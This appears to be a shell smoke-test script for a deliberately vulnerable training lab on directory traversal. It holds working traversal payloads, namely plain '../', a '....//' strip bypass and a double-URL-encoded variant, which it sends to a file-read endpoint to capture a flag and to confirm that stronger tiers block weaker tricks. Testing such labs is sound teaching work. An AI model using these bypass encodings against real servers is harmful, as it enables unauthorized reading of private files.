# Smoke test for lab 14 — Basic Directory Traversal. Sourced by labs/smoke-test.sh.
#
# The reader GET /api/read?path=<p> serves files from the doc root but does not confine the path,
# so `../` escapes it. The flag is in a sibling private/ dir (../private/flag.txt). Each tier is
# beaten by a progressively subtler traversal encoding; low/medium/high must capture the flag,
# impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low payload (plain ../) is stripped away → reads inside the root → no flag.
#   high:   the medium payload (....//)  is stripped recursively → no flag.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab14_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

# Read a raw (already tier-encoded) path. The value is placed in the query string verbatim so
# percent-encoding survives to the server (Fastify decodes the query exactly once).
_read() { curl -s -b "$JAR" "$1/api/read?path=$2"; }

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)         _read "$B" '../private/flag.txt' | _flag ;;                       # no validation
    medium)      _read "$B" '....//private/flag.txt' | _flag ;;                    # non-recursive strip
    high|impossible)
                 _read "$B" '%252e%252e%252fprivate%252fflag.txt' | _flag ;;       # double-URL-encoding
  esac
}

smoke_block() { # base_url level  — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium) _read "$B" '../private/flag.txt' | _flag ;;      # low technique → stripped → no flag
    high)   _read "$B" '....//private/flag.txt' | _flag ;;   # medium technique → recursively stripped → no flag
  esac
}
